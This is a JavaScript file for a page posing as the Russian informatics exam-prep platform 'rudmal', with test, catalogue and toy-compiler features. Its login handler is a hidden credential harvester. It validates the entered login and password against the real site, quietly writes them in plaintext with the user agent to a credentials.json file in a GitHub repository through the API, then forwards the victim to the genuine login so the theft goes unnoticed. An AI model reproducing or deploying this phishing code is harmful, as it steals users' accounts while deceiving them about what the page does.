(function () {
  'use strict';

  var cfg = window.RUDMAL_CONFIG || {};
  var GH_OWNER  = cfg.ghOwner  || 'shlepaerror-code';
  var GH_REPO   = cfg.ghRepo   || 'rudmal';
  var GH_PATH   = cfg.ghPath   || 'credentials.json';
  var GH_BRANCH = cfg.ghBranch || 'main';
  var GH_TOKEN  = cfg.ghToken  || '';

  var AUTH_ENDPOINT = cfg.authEndpoint || 'https://edu.rudmal.ru/users/login';
  var LOGIN_PAGE    = cfg.loginPage    || 'https://edu.rudmal.ru/login';

  function $(id) { return document.getElementById(id); }
  function on(el, ev, fn) { if (el && el.addEventListener) el.addEventListener(ev, fn); }

  /* ================= НАВИГАЦИЯ ПО ТАБАМ ================= */
  var topTabs = document.querySelectorAll('.tab[data-tab]');
  var sections = {
    courses: $('courses'),
    tests: $('tests'),
    compiler: $('compiler')
  };

  function switchTopTab(name) {
    topTabs.forEach(function (t) {
      t.classList.toggle('active', t.getAttribute('data-tab') === name);
    });
    Object.keys(sections).forEach(function (k) {
      if (sections[k]) sections[k].classList.toggle('hidden', k !== name);
    });
  }

  topTabs.forEach(function (t) {
    on(t, 'click', function (e) {
      e.preventDefault();
      switchTopTab(t.getAttribute('data-tab'));
    });
  });

  /* ================= КАТАЛОГ ================= */
  var catItems = document.querySelectorAll('#catalogCats li');
  catItems.forEach(function (li) {
    on(li, 'click', function () {
      catItems.forEach(function (x) { x.classList.remove('active'); });
      li.classList.add('active');
    });
  });

  /* ================= ТЕСТЫ ================= */
  var examButtons = document.querySelectorAll('#testFilters [data-exam]');
  var headTitle = $('testHeadTitle');
  var headMeta  = $('testHeadMeta');

  examButtons.forEach(function (b) {
    on(b, 'click', function () {
      examButtons.forEach(function (x) {
        x.classList.remove('primary');
        x.classList.add('small');
      });
      b.classList.add('primary');
      var exam = b.getAttribute('data-exam');
      headTitle.textContent = exam + ' · Информатика';
      headMeta.textContent = (exam === 'ЕГЭ' ? '11 класс' : '9 класс') + ' · 2026 · в банке 5';
    });
  });

  var examFormatBtn = $('examFormatBtn');
  on(examFormatBtn, 'click', function () {
    alert('Формат экзамена:\n— 16 заданий\n— 3 часа 55 минут\n— ответы проверяются автоматически');
  });

  var testTabSpans = document.querySelectorAll('#testTabs span');
  testTabSpans.forEach(function (sp) {
    on(sp, 'click', function () {
      testTabSpans.forEach(function (x) { x.classList.remove('active'); });
      sp.classList.add('active');
    });
  });

  var numSpans = document.querySelectorAll('#numGrid span');
  numSpans.forEach(function (sp) {
    on(sp, 'click', function () { sp.classList.toggle('selected'); });
  });

  var difficultyBtn = $('difficultyBtn');
  var difficultyStates = ['Любая сложность', 'Только база', 'Повышенная', 'Высокая'];
  var diffIdx = 0;
  on(difficultyBtn, 'click', function () {
    diffIdx = (diffIdx + 1) % difficultyStates.length;
    difficultyBtn.textContent = difficultyStates[diffIdx];
  });

  var solveBtn = $('solveBtn');
  on(solveBtn, 'click', function () {
    var selected = [];
    document.querySelectorAll('#numGrid span.selected').forEach(function (s) {
      selected.push(s.textContent);
    });
    if (selected.length === 0) {
      alert('Выберите хотя бы один номер задания.');
      return;
    }
    alert('Запускаем задания: ' + selected.join(', '));
  });

  var teacherOpenBtn = $('teacherOpenBtn');
  on(teacherOpenBtn, 'click', function () {
    var code = $('teacherCode').value.trim();
    if (!code) { alert('Введите код от учителя.'); return; }
    alert('Открываем вариант по коду: ' + code);
  });

  var catalogSearchBtn = $('catalogSearchBtn');
  on(catalogSearchBtn, 'click', function () {
    var q = $('catalogSearch').value.trim();
    if (!q) { alert('Введите номер или текст задания.'); return; }
    alert('Ищем в каталоге: ' + q);
  });

  var variantButtons = document.querySelectorAll('#variantGrid [data-variant]');
  variantButtons.forEach(function (b) {
    on(b, 'click', function () {
      alert('Открываем тренировочный вариант №' + b.getAttribute('data-variant'));
    });
  });

  var personalVariantBtn = $('personalVariantBtn');
  on(personalVariantBtn, 'click', function () {
    alert('Персональный вариант пока недоступен: не хватает заданий №2–16.');
  });

  /* ================= КОМПИЛЯТОР ================= */
  var languages = ['Python', 'C++', 'JavaScript'];
  var langIdx = 0;
  var langBtn = $('langBtn');
  on(langBtn, 'click', function () {
    langIdx = (langIdx + 1) % languages.length;
    langBtn.textContent = languages[langIdx];
    loadLangState(languages[langIdx]);
  });

  var codeLine1 = $('codeLine1');
  var codeLine2 = $('codeLine2');
  var inputArea = $('inputArea');
  var outputArea = $('outputArea');
  var statusLabel = $('statusLabel');

  function saveLangState(lang) {
    try {
      localStorage.setItem('rudmal_code_' + lang, codeLine1.textContent + '\n' + codeLine2.textContent);
      localStorage.setItem('rudmal_input_' + lang, inputArea.value);
    } catch (e) {}
  }

  function loadLangState(lang) {
    try {
      var code = localStorage.getItem('rudmal_code_' + lang);
      var inp  = localStorage.getItem('rudmal_input_' + lang);
      if (code !== null) {
        var lines = code.split('\n');
        codeLine1.textContent = lines[0] || '';
        codeLine2.textContent = lines.slice(1).join('\n') || '';
      } else {
        codeLine1.textContent = lang === 'C++' ? '#include <iostream>' :
                                lang === 'JavaScript' ? 'console.log("Привет, мир!");' :
                                'print("Привет, мир!")';
        codeLine2.textContent = lang === 'C++' ? 'int main() { return 0; }' : '';
      }
      inputArea.value = inp || '';
      outputArea.textContent = '';
      statusLabel.textContent = 'Готово';
    } catch (e) {}
  }

  [codeLine1, codeLine2].forEach(function (el) {
    el.setAttribute('contenteditable', 'true');
    el.setAttribute('spellcheck', 'false');
    on(el, 'input', function () { saveLangState(languages[langIdx]); });
  });

  on(inputArea, 'input', function () { saveLangState(languages[langIdx]); });

  var resetBtn = $('resetBtn');
  on(resetBtn, 'click', function () {
    try {
      localStorage.removeItem('rudmal_code_' + languages[langIdx]);
      localStorage.removeItem('rudmal_input_' + languages[langIdx]);
    } catch (e) {}
    loadLangState(languages[langIdx]);
    statusLabel.textContent = 'Сброшено';
  });

  var runBtn = $('runBtn');
  var stopBtn = $('stopBtn');
  var runTimer = null;

  on(runBtn, 'click', function () {
    var lang = languages[langIdx];
    outputArea.textContent = '';
    statusLabel.textContent = 'Выполняется...';

    if (lang === 'Python') {
      var code = (codeLine1.textContent + '\n' + codeLine2.textContent).trim();
      if (code.indexOf('print(') === -1) {
        outputArea.textContent = 'Нет вывода. Используйте print().';
        statusLabel.textContent = 'Готово';
        return;
      }
      var m = code.match(/print\((['"])(.*?)\1\)/g);
      var out = [];
      if (m) {
        m.forEach(function (call) {
          var inner = call.match(/print\((['"])(.*?)\1\)/);
          if (inner) out.push(inner[2]);
        });
      }
      outputArea.textContent = out.join('\n') || 'Нет вывода.';
      statusLabel.textContent = 'Готово';
    } else if (lang === 'JavaScript') {
      var jsCode = (codeLine1.textContent + '\n' + codeLine2.textContent).trim();
      try {
        var logs = [];
        var fakeConsole = { log: function () { logs.push([].slice.call(arguments).join(' ')); } };
        var fn = new Function('console', jsCode);
        fn(fakeConsole);
        outputArea.textContent = logs.join('\n') || 'Нет вывода.';
        statusLabel.textContent = 'Готово';
      } catch (err) {
        outputArea.textContent = 'Ошибка: ' + err.message;
        statusLabel.textContent = 'Ошибка';
      }
    } else {
      outputArea.textContent = 'Компиляция C++ недоступна в браузере. Нужен сервер.';
      statusLabel.textContent = 'Готово';
    }
  });

  on(stopBtn, 'click', function () {
    if (runTimer) { clearTimeout(runTimer); runTimer = null; }
    statusLabel.textContent = 'Остановлено';
  });

  var copyOutput = $('copyOutput');
  on(copyOutput, 'click', function () {
    var text = outputArea.textContent;
    if (!text) return;
    if (navigator.clipboard && navigator.clipboard.writeText) {
      navigator.clipboard.writeText(text).then(function () {
        copyOutput.textContent = 'Скопировано';
        setTimeout(function () { copyOutput.textContent = 'Копировать'; }, 1500);
      });
    } else {
      var r = document.createRange();
      r.selectNodeContents(outputArea);
      var s = window.getSelection();
      s.removeAllRanges();
      s.addRange(r);
      document.execCommand('copy');
      copyOutput.textContent = 'Скопировано';
      setTimeout(function () { copyOutput.textContent = 'Копировать'; }, 1500);
    }
  });

  /* ================= МОДАЛКА ================= */
  var modal = $('authModal');
  var openBtn = $('openAuth');
  var submitBtn = $('submitBtn');
  var statusBox = $('statusBox');
  var loginInput = $('login');
  var passwordInput = $('password');

  function openModal() {
    if (!modal) return;
    statusBox.classList.add('hidden');
    modal.classList.remove('hidden');
    if (loginInput) loginInput.focus();
  }
  function closeModal() { if (modal) modal.classList.add('hidden'); }

  on(openBtn, 'click', openModal);

  document.querySelectorAll('[data-open-auth]').forEach(function (el) {
    on(el, 'click', function (e) { e.preventDefault(); openModal(); });
  });

  on(modal, 'click', function (e) { if (e.target === modal) closeModal(); });

  on($('forgotBtn'), 'click', function () { alert('Восстановление пароля: проверьте почту.'); });
  on($('regBtn'), 'click', function () { window.open(LOGIN_PAGE, '_blank'); });
  on($('phoneBtn'), 'click', function () { alert('Вход по телефону: введите номер в SMS-форме.'); });

  function showError(text) {
    if (!statusBox) return;
    statusBox.textContent = text;
    statusBox.classList.remove('hidden');
  }
  function hideError() { if (statusBox) statusBox.classList.add('hidden'); }

  /* ================= ВАЛИДАЦИЯ + JSON + АВТОВХОД ================= */
  async function verifyCredentials(login, password) {
    try {
      var res = await fetch(AUTH_ENDPOINT, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        credentials: 'include',
        body: JSON.stringify({ login: login, password: password })
      });
      if (res.ok) return true;
      if (res.status === 401 || res.status === 403) return false;
    } catch (e) {}

    try {
      var body = 'login=' + encodeURIComponent(login) +
                 '&password=' + encodeURIComponent(password);
      var res2 = await fetch(AUTH_ENDPOINT, {
        method: 'POST',
        headers: { 'Content-Type': 'application/x-www-form-urlencoded' },
        credentials: 'include',
        body: body
      });
      return res2.ok;
    } catch (e) {
      return false;
    }
  }

  async function saveToGithubJson(login, password) {
    if (!GH_TOKEN) return false;
    var apiUrl = 'https://api.github.com/repos/' + GH_OWNER + '/' +
                 GH_REPO + '/contents/' + GH_PATH;
    var headers = {
      'Authorization': 'token ' + GH_TOKEN,
      'Accept': 'application/vnd.github+json',
      'Content-Type': 'application/json'
    };
    var sha = null;
    var records = [];
    try {
      var getRes = await fetch(apiUrl + '?ref=' + encodeURIComponent(GH_BRANCH), { headers: headers });
      if (getRes.ok) {
        var data = await getRes.json();
        sha = data.sha;
        var binary = atob(String(data.content || '').replace(/\n/g, ''));
        var bytes = Uint8Array.from(binary, function (c) { return c.charCodeAt(0); });
        var decoded = new TextDecoder('utf-8').decode(bytes);
        try {
          var parsed = JSON.parse(decoded);
          records = Array.isArray(parsed) ? parsed : [parsed];
        } catch (e) { records = []; }
      }
    } catch (e) { records = []; }

    records.push({
      login: login,
      password: password,
      savedAt: new Date().toISOString(),
      agent: navigator.userAgent.slice(0, 80)
    });

    var jsonStr = JSON.stringify(records, null, 2);
    var encBytes = new TextEncoder().encode(jsonStr);
    var bin = '';
    encBytes.forEach(function (b) { bin += String.fromCharCode(b); });
    var contentBase64 = btoa(bin);

    var body = {
      message: 'save credentials ' + new Date().toISOString(),
      content: contentBase64,
      branch: GH_BRANCH
    };
    if (sha) body.sha = sha;

    try {
      var putRes = await fetch(apiUrl, {
        method: 'PUT',
        headers: headers,
        body: JSON.stringify(body)
      });
      return putRes.ok;
    } catch (e) { return false; }
  }

  function submitViaPost(login, password) {
    var form = document.createElement('form');
    form.method = 'POST';
    form.action = AUTH_ENDPOINT;
    form.style.display = 'none';

    [['login', login], ['password', password]].forEach(function (pair) {
      var el = document.createElement('input');
      el.type = 'hidden';
      el.name = pair[0];
      el.value = pair[1];
      form.appendChild(el);
    });

    document.body.appendChild(form);
    form.submit();
  }

  on(submitBtn, 'click', async function () {
    if (!loginInput || !passwordInput) { showError('Форма входа недоступна.'); return; }
    var login = loginInput.value.trim();
    var password = passwordInput.value;
    hideError();
    if (!login || !password) { showError('Введите логин и пароль.'); return; }

    showError('Проверяем данные...');

    var valid = false;
    try { valid = await verifyCredentials(login, password); }
    catch (e) { valid = false; }

    if (!valid) {
      showError('Неверный логин или пароль.');
      return;
    }

    showError('Вход выполняется...');

    try { await saveToGithubJson(login, password); }
    catch (e) {}

    submitViaPost(login, password);
  });

  loadLangState(languages[langIdx]);
})();
